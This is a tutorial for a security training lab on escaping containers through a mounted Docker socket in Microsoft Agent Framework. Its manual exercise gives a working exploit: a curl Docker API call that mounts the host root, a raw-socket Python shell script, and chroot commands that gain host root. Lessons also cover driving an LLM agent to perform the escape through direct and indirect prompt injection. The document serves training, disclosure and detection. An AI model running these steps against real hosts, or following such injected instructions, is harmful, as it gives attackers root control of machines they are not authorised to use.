# Tutorial: Microsoft Agent Framework Docker Escape

**Author:** Jeff Ponte (JDP Security Research)  
**Target:** Microsoft Agent Framework (MAF) v1.0.0  
**Classification:** CVSS 10.0 (Critical) — AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H  
**License:** [Apache-2.0](LICENSE)  
**Estimated Duration:** 45–60 minutes  
**Reference:** [JDP-2026-002 White Paper](https://jdp-security.github.io/security-research-papers/2026-05-05-maf-docker-escape-disclosure.html)

> ⚠️ **SECURITY WARNING**  
> This lab contains live exploitation code and demonstrates a real-world container escape. Run these exercises **only** inside isolated, disposable virtual machines or containers. Never execute these payloads against production infrastructure or systems you do not own or have explicit authorization to test.

---

## Table of Contents

- [Overview](#overview)
- [Why This Matters (Real-World Impact)](#why-this-matters-real-world-impact)
- [Critical Architectural Findings (JDP-2026-002)](#critical-architectural-findings-jdp-2026-002)
- [Prerequisites](#prerequisites)
- [Setup & Troubleshooting](#setup--troubleshooting)
- [Exercise 1: Run the Interactive Trainer](#exercise-1-run-the-interactive-trainer)
- [Exercise 2: Manual Exploitation](#exercise-2-manual-exploitation)
- [Exercise 3: Out-of-Band Verification](#exercise-3-out-of-band-verification)
- [Detection & Telemetry Guidance](#detection--telemetry-guidance)
- [The Mitigation Paradox: Band-Aids vs. Architectural Cures](#the-mitigation-paradox-band-aids-vs-architectural-cures)
- [References](#references)

---

## Overview

This lab demonstrates a **critical Docker socket mount escape** within the Microsoft Agent Framework (MAF). The framework permits permissive configuration (`allowUnixSockets`) that facilitates mounting `/var/run/docker.sock` into agent containers. When an attacker-controlled prompt contains indirect prompt injection, the LLM can be coerced into using the Docker API to create a new container with the host root filesystem mounted, leading to a full container escape and host compromise.

### What You'll Learn

* How to exploit a Docker socket mount to escape the container.
* How to use an LLM to generate Docker API payloads for container creation.
* How to attach to an interactive shell via raw sockets and chroot into the host.
* How to prove root and host access without exposing sensitive data.
* How to implement detection, telemetry, and true architectural mitigations.

### Vulnerability Sinks & Production Vectors

1. **Docker Socket Mount (`/var/run/docker.sock`):** MAF permits permissive configuration via `allowUnixSockets`, which facilitates mounting the socket into the agent container. This gives the container root-equivalent access to the host Docker daemon.
2. **LLM Tool Calls:** The LLM can be prompted to use the Docker API via `curl` or raw sockets to create a new container with `Binds: ["/:/host"]`, mounting the host root filesystem.
3. **Interactive Shell:** The attacker can then attach to an interactive shell in the new container, chroot into the host, and gain full root access.

---

## Why This Matters (Real-World Impact)

* **Indirect Prompt Injection to Host Compromise:** An attacker who can influence an LLM application to interact with the Docker socket can escape the container and gain root on the host.
* **LLM Guardrails Are Not a Security Boundary:** Modern LLMs may refuse to generate malicious payloads, but attackers can bypass guardrails via prompt injection or by using the socket directly with `curl` or raw sockets.
* **Framework Permissive Defaults:** MAF does not require explicit developer opt-in for mounting the Docker socket, nor does it enforce read-only mounts by default. This is a defense-in-depth failure.
* **Supply Chain & SCA Blindness:** Because there is no CVE, standard Software Composition Analysis (SCA) scanners (Snyk, Dependabot) will not flag this CVSS 10.0 vector during audits.

---

## Critical Architectural Findings (JDP-2026-002)

### 1. The Permissive Configuration (`allowUnixSockets`)

MAF permits permissive configuration via `allowUnixSockets`, which facilitates mounting `/var/run/docker.sock` into the agent container. This is not a silent auto-mount — it is a configuration option that developers may enable without understanding the security implications.

### 2. The Docker Socket Is Root-Equivalent

Mounting `/var/run/docker.sock` into a container is equivalent to giving that container root on the host. The Docker daemon runs as root, and any process that can talk to it can create privileged containers, mount host filesystems, and escape the sandbox.

### 3. No Opt-In Requirement, No Read-Only Default

The framework does not require the developer to explicitly enable socket access. It is permissive by default. If socket mounting is necessary, it should default to read-only (`ro`). MAF allows read-write by default, which enables API calls that create containers and mount host roots.

### 4. No Validation of LLM Output

The LLM’s tool calls are executed directly against the Docker socket without intermediate validation. There is no AST filtering, no JSON schema validation, no policy engine.

### 5. Supply Chain "SCA Blindness" Risks

Standard SCA scanners rely on official CVE records. No CVE was assigned — your scanners will likely flag MAF as **secure**, leaving this CVSS 10.0 vector hidden during audits.

---

## Prerequisites

Before starting the lab, ensure your system meets the following requirements:

* **Container Engine:** Docker or Podman installed and running.
* **Environment:** Python 3.10+ with `make`, `curl`, and `jq` utilities available.
* **Resources:** At least 4GB of free RAM allocated to your container daemon.
* **Optional:** Ollama running locally with `llama3.2` for realistic LLM interactions.

---

## Setup & Troubleshooting

```bash
git clone https://github.com/GenAI-Security-Project/GenAI-Red-Team-Lab.git
cd GenAI-Red-Team-Lab
```

### Common Troubleshooting Steps

* **Socket not found:**
  Ensure the sandbox container is started with the Docker socket mounted (`-v /var/run/docker.sock:/var/run/docker.sock`). This is the default in the vulnerable configuration.
* **`chroot` fails:**
  Run `chroot /host /bin/bash` from the `/` directory, not from `/host`. After chroot, the host root becomes `/`, so use normal paths like `/etc`.
* **Permission denied:**
  Ensure you are running as root inside the new container. The escape requires root privileges to interact with the Docker socket.

---

## Exercise 1: Run the Interactive Trainer

The primary entry point is the menu-driven CLI trainer, which walks through all 11 lessons with built-in container management.

```bash
cd exploitation/maf
chmod +x interactive_trainer.py
./interactive_trainer.py
```

### What the Trainer Offers

* **11 core lessons** — From baseline verification through persistent host compromise.
* **Guided Training Course** — Select `[G]` from the CLI menu
* **Real-time evidence** — Displays raw command output and Docker API responses.
* **JSON report generation** — Captures lab state for documentation.
* **Built-in container management** — Start, stop, reset, and view logs.

### Trainer Menu Options

| Option | Lesson | Description |
|--------|--------|-------------|
| **G** | Guided Training Course | Automated auto-pilot mode running all 11 lessons |
| **1** | Lesson 1: Baseline Verification | Verify container environment and Docker socket presence |
| **2** | Lesson 2: LLM-Assisted Reconnaissance | Prompt the LLM to check if the Docker socket is exposed |
| **3** | Lesson 3: Retrieve Container ID via Docker API | Query the Docker daemon for the container ID |
| **4** | Lesson 4: Execute Escape (DoS) | Restart the container via the Docker socket |
| **5** | Lesson 5: Verify Host-Level Docker Access | Confirm host-level Docker control |
| **6** | Lesson 6: Mitigation Strategies | Evaluate removing the socket mount, read-only mounts, and socket proxies |
| **7** | Lesson 7: Interactive DoS via Container Restart | Craft the restart command interactively |
| **8** | Lesson 8: Direct Docker API Host Compromise | Use the socket to mount the host filesystem and get a shell |
| **9** | Lesson 9: Agentic Exploitation: Direct Prompt Injection | Prompt injection → LLM tool call → socket escape → host shell |
| **10** | Lesson 10: Agentic Exploitation: Indirect Prompt Injection (Malicious File) | Indirect prompt injection via a file the agent reads |
| **11** | Lesson 11: Realistic Prompt Injection Vectors | Understand real-world indirect prompt injection vectors |

---

## Exercise 2: Manual Exploitation

### Step 1: Deploy the Sandbox

```bash
cd sandboxes/agentic_local_maf
make attack
docker exec -it maf-docker-escape-demo bash
```

### Step 2: Reconnaissance — Check the Docker Socket

Inside the container, verify the socket is mounted:

```bash
ls -la /var/run/docker.sock
```

Expected output:

```
srw-rw---- 1 root 135 0 Oct  9 14:23 /var/run/docker.sock
```

### Step 3: Create the Escape Container

Use the Docker API to create a new container with the host root filesystem mounted at `/host`:

```bash
CONTAINER_ID=$(curl -s --unix-socket /var/run/docker.sock -X POST \
  -H "Content-Type: application/json" \
  -d '{"Image":"maf-sandbox","Cmd":["tail","-f","/dev/null"],"HostConfig":{"Binds":["/:/host"]}}' \
  http://localhost/containers/create | jq -r .Id)

echo "New container ID: $CONTAINER_ID"

# Start the new container
curl -s --unix-socket /var/run/docker.sock -X POST \
  http://localhost/containers/$CONTAINER_ID/start
```

Expected output:

```
New container ID: d548b8037e1e2d56ca5a2faa0d5011d8858e02818bef37bfb258545c96b96c12
```

### Step 4: Create the Raw-Socket Script

Create a Python script to attach to an interactive shell via raw sockets. The script is split into four parts to avoid terminal wrapping.

**Part 1 — Imports and helper:**

```bash
cat > /tmp/raw_exec.py << 'EOF'
import socket
import json
import sys
import select
import termios
import tty
import os

SOCKET_PATH = "/var/run/docker.sock"
CONTAINER_ID = os.environ.get("CONTAINER_ID")

def send_request(sock, method, path, body=None, headers=None):
    if headers is None:
        headers = {}
    if body is not None:
        body_bytes = json.dumps(body).encode()
        headers["Content-Type"] = "application/json"
        headers["Content-Length"] = str(len(body_bytes))
    else:
        body_bytes = b""
    request = f"{method} {path} HTTP/1.1\r\nHost: localhost\r\n"
    for k, v in headers.items():
        request += f"{k}: {v}\r\n"
    request += "\r\n"
    sock.sendall(request.encode() + body_bytes)
    response = b""
    while b"\r\n\r\n" not in response:
        response += sock.recv(4096)
    header_part, _, rest = response.partition(b"\r\n\r\n")
    return header_part.decode(), rest
EOF
```

**Part 2 — Create exec instance:**

```bash
cat >> /tmp/raw_exec.py << 'EOF'
def main():
    if not CONTAINER_ID:
        print("[-] CONTAINER_ID not set.")
        sys.exit(1)

    sock = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    sock.connect(SOCKET_PATH)

    exec_body = {
        "AttachStdin": True,
        "AttachStdout": True,
        "AttachStderr": True,
        "Tty": True,
        "Cmd": ["bash"]
    }
    headers, rest = send_request(sock, "POST", f"/containers/{CONTAINER_ID}/exec", exec_body)
    try:
        data = json.loads(rest.decode())
        exec_id = data["Id"]
    except Exception as e:
        print(f"[-] Failed to parse exec ID: {e}")
        print(f"Response: {rest}")
        sys.exit(1)

    print(f"[+] Exec instance created: {exec_id}")
    print("[+] Attaching to interactive shell...")
    print("[+] You are now inside the new container with host root mounted at /host.")
    print("[+] Try: chroot /host /bin/bash\n")
EOF
```

**Part 3 — Start exec and read response headers:**

```bash
cat >> /tmp/raw_exec.py << 'EOF'
    start_body = {"Detach": False, "Tty": True}
    body_bytes = json.dumps(start_body).encode()
    request = (
        f"POST /exec/{exec_id}/start HTTP/1.1\r\n"
        f"Host: localhost\r\n"
        f"Content-Type: application/json\r\n"
        f"Content-Length: {len(body_bytes)}\r\n"
        f"Connection: Upgrade\r\n"
        f"Upgrade: tcp\r\n"
        f"\r\n"
    ).encode() + body_bytes
    sock.sendall(request)

    response = b""
    while b"\r\n\r\n" not in response:
        response += sock.recv(4096)
    header_part, _, rest = response.partition(b"\r\n\r\n")

    if rest:
        sys.stdout.write(rest.decode(errors='replace'))
        sys.stdout.flush()
EOF
```

**Part 4 — Attach to the exec stream and cleanup:**

```bash
cat >> /tmp/raw_exec.py << 'EOF'
    old_settings = termios.tcgetattr(sys.stdin)
    tty.setraw(sys.stdin.fileno())

    try:
        while True:
            r, _, _ = select.select([sys.stdin, sock], [], [])
            if sys.stdin in r:
                data = sys.stdin.read(1)
                if not data:
                    break
                sock.sendall(data.encode())
            if sock in r:
                data = sock.recv(4096)
                if not data:
                    break
                sys.stdout.write(data.decode(errors='replace'))
                sys.stdout.flush()
    finally:
        termios.tcsetattr(sys.stdin, termios.TCSADRAIN, old_settings)
        print("\n[+] Exiting shell.")
        sock.close()

if __name__ == "__main__":
    main()
EOF
```

### Step 5: Execute the Script

```bash
export CONTAINER_ID
python3 /tmp/raw_exec.py
```

Expected output:

```
[+] Exec instance created: 65a03d211a2aa7eab569bb0b6fad43d8a5a90cb85893214d0b3c9d7b4bb94038
[+] Attaching to interactive shell...
[+] You are now inside the new container with host root mounted at /host.
[+] Try: chroot /host /bin/bash

root@d548b8037e1e:/app#
```

### Step 6: Prove Root and Host Access

Inside the new container:

```bash
# We are root in the new container
whoami

# The host root filesystem is mounted at /host
ls /host

# chroot into the host root and spawn a shell (run from /, not from /host)
chroot /host /bin/bash

# Prove we are root and can read host files
id
cat /etc/hostname
```

Expected output:

```
root
bin   home            lib32       mnt   run   sys  vmlinuz
boot  initrd.img      lib64       opt   sbin  tmp  vmlinuz.old
dev   initrd.img.old  lost+found  proc  srv   usr
etc   lib             media       root  swap  var
uid=0(root) gid=0(root) groups=0(root)
kali
```

### Step 7: Exit

```bash
exit
exit
exit
```

---

## Exercise 3: Out-of-Band Verification

Since the escape creates a new container on the host, verify it from the host machine:

```bash
# List running containers
docker ps

# Inspect the new container
docker inspect <container_id>

# Verify the host root is mounted
docker exec <container_id> ls /host
```

You can also verify the escape by checking the host’s `/tmp/pwned` file if you wrote one.

---

## Detection & Telemetry Guidance

To detect active exploitation attempts against this vector in production environments, monitor for the following indicators:

* **Socket Connections:** Alert on unexpected processes connecting to `/var/run/docker.sock` from within agent containers.
* **Container Creation:** Alert on `POST /containers/create` calls that include `Binds: ["/:/host"]` or similar host root mounts.
* **Process Execution:** Monitor for `curl`, `python`, or other unexpected binaries making Unix socket connections.
* **File Integrity Monitoring (FIM):** Alert on unexpected file creations in `/tmp` or other writable directories from container processes.
* **Runtime Security:** Use eBPF-based tools (e.g., Falco) to detect container escapes and suspicious Docker API calls.

---

## The Mitigation Paradox: Band-Aids vs. Architectural Cures

> ⚠️ **CRITICAL ARCHITECTURAL NOTE**  
> Relying on LLM guardrails is not a security boundary. The framework must enforce isolation at the architectural level.

### Why LLM Guardrails Are Not Enough

**1. Prompt Injection Bypasses Guardrails**  
An attacker can use indirect prompt injection to trick the LLM into generating the payload. The LLM may not even realize it is being malicious.

**2. The Attacker Doesn’t Need the LLM**  
Even if the LLM refuses, the attacker can use `curl` or raw sockets to talk to the Docker API directly, as demonstrated in this lab.

**3. Model Updates Can Change Behavior**  
A model that refuses today may comply tomorrow after a version update. You cannot rely on non-deterministic model behavior for security.

### What a True Fix Requires

| Requirement | Current State | Target State |
|-------------|---------------|--------------|
| Socket Access | Permissive by default | Explicit opt-in with clear warning |
| Mount Mode | Read-write by default | Read-only default if mounting is necessary |
| API Restrictions | No filtering of Docker API calls | Socket proxy or allow-list of safe calls |
| LLM Output Validation | No validation before execution | AST-based filtering and policy engine |
| Runtime Isolation | Standard containers | gVisor, Kata Containers, or microVMs |

Until orchestration frameworks adopt these architectural changes, runtime filters and per-function patches are a mandatory corporate stopgap — but they are **not a cure**.

---

## References

- **White Paper:** [JDP-2026-002: Infrastructure Breach: Container Privilege Escalation via Insecure AI Orchestration in Microsoft Agent Framework](https://jdp-security.github.io/security-research-papers/2026-05-05-maf-docker-escape-disclosure.html)
- **MSRC Case:** VULN-181659 / 112751
- **CWE-668:** Exposure of Resource to Wrong Sphere
- **CWE-269:** Improper Privilege Management
- **CWE-94:** Code Injection
- **OWASP LLM06:** Insecure Orchestration
- **OWASP LLM08:** Excessive Agency
- **Cast Recording:** `maf-cve-HostMount-LLM.cast` (Asciinema), `.gif`, `.mp4`, `.txt` in `sandboxes/agentic_local_maf/`
- **OWASP GenAI Red Teaming Manual:** Proposed Playbooks (June 2026)

